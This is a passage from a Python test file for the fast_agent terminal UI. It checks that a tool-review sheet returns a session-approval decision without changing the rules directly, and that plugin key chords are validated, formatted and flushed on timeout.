    # Pressing 'a' on sheet3 returns approve_session decision WITHOUT mutating rules directly
    sheet3 = ToolReviewSheet(
        ToolReviewRequest(
            plugin_name="guard",
            agent_name="dev",
            items=(ToolReviewItem(call=call),),
        ),
        rules=rules,
        cwd=tmp_path,
        no_color=True,
    )
    step_always = sheet3.handle(TextEvent("a"))
    assert step_always is not None and step_always.done is True
    assert step_always.result is not None
    assert step_always.result.decisions["e1"].verdict == "approve_session"
    assert rules.list_rules() == {}  # single owner: run_with_session_rules commits rules


def test_plugin_keymap_rejects_bare_leaders_and_formats_continuations() -> None:
    from fast_agent.ui.live.plugin_keymap import (
        DEFAULT_CHORD_TIMEOUT_S,
        format_chord_pending,
    )

    assert DEFAULT_CHORD_TIMEOUT_S == 2.0

    km = build_plugin_keymap(
        {
            "bad_bare": PluginCommandActionSpec(
                name="bad_bare", description="bad", handler="a.py:f", key="r"
            ),
            "bad_chord": PluginCommandActionSpec(
                name="bad_chord", description="bad", handler="a.py:f", key="g g"
            ),
            "review": PluginCommandActionSpec(
                name="review", description="review", handler="a.py:f", key="c-x c-r"
            ),
            "ship": PluginCommandActionSpec(
                name="ship", description="ship", handler="a.py:f", key="c-x p"
            ),
        }
    )
    assert {b.command for b in km.bindings} == {"/review", "/ship"}
    assert len(km.conflicts) == 2

    matcher = ChordMatcher(km)
    ev1 = KeyEvent("ctrl_x")
    pending = matcher.feed("ctrl_x", ev1, now=10.0)
    assert isinstance(pending, ChordPending)
    assert pending.prefix_display == "ctrl+x"
    assert ("ctrl+r", "/review") in pending.continuations
    assert ("p", "/ship") in pending.continuations
    toast = format_chord_pending(pending, max_cols=72)
    assert "ctrl+x …" in toast
    assert "ctrl+r /review" in toast
    assert "Esc cancel" in toast
    assert len(format_chord_pending(pending, max_cols=24)) <= 24

    # force_flush returns buffered_keys & buffered_events and clears pending
    flushed = matcher.force_flush()
    assert isinstance(flushed, ChordMiss)
    assert flushed.buffered_keys == ("ctrl_x",)
    assert flushed.buffered_events == (ev1,)
    assert matcher.is_pending is False
    assert matcher.force_flush() is None

    # flush_timeout honors 2.0s default timeout
    matcher.feed("ctrl_x", ev1, now=20.0)
    assert matcher.flush_timeout(now=21.5) is None
    timed_out = matcher.flush_timeout(now=22.1)
    assert isinstance(timed_out, ChordMiss)
    assert timed_out.buffered_keys == ("ctrl_x",)
    assert timed_out.buffered_events == (ev1,)
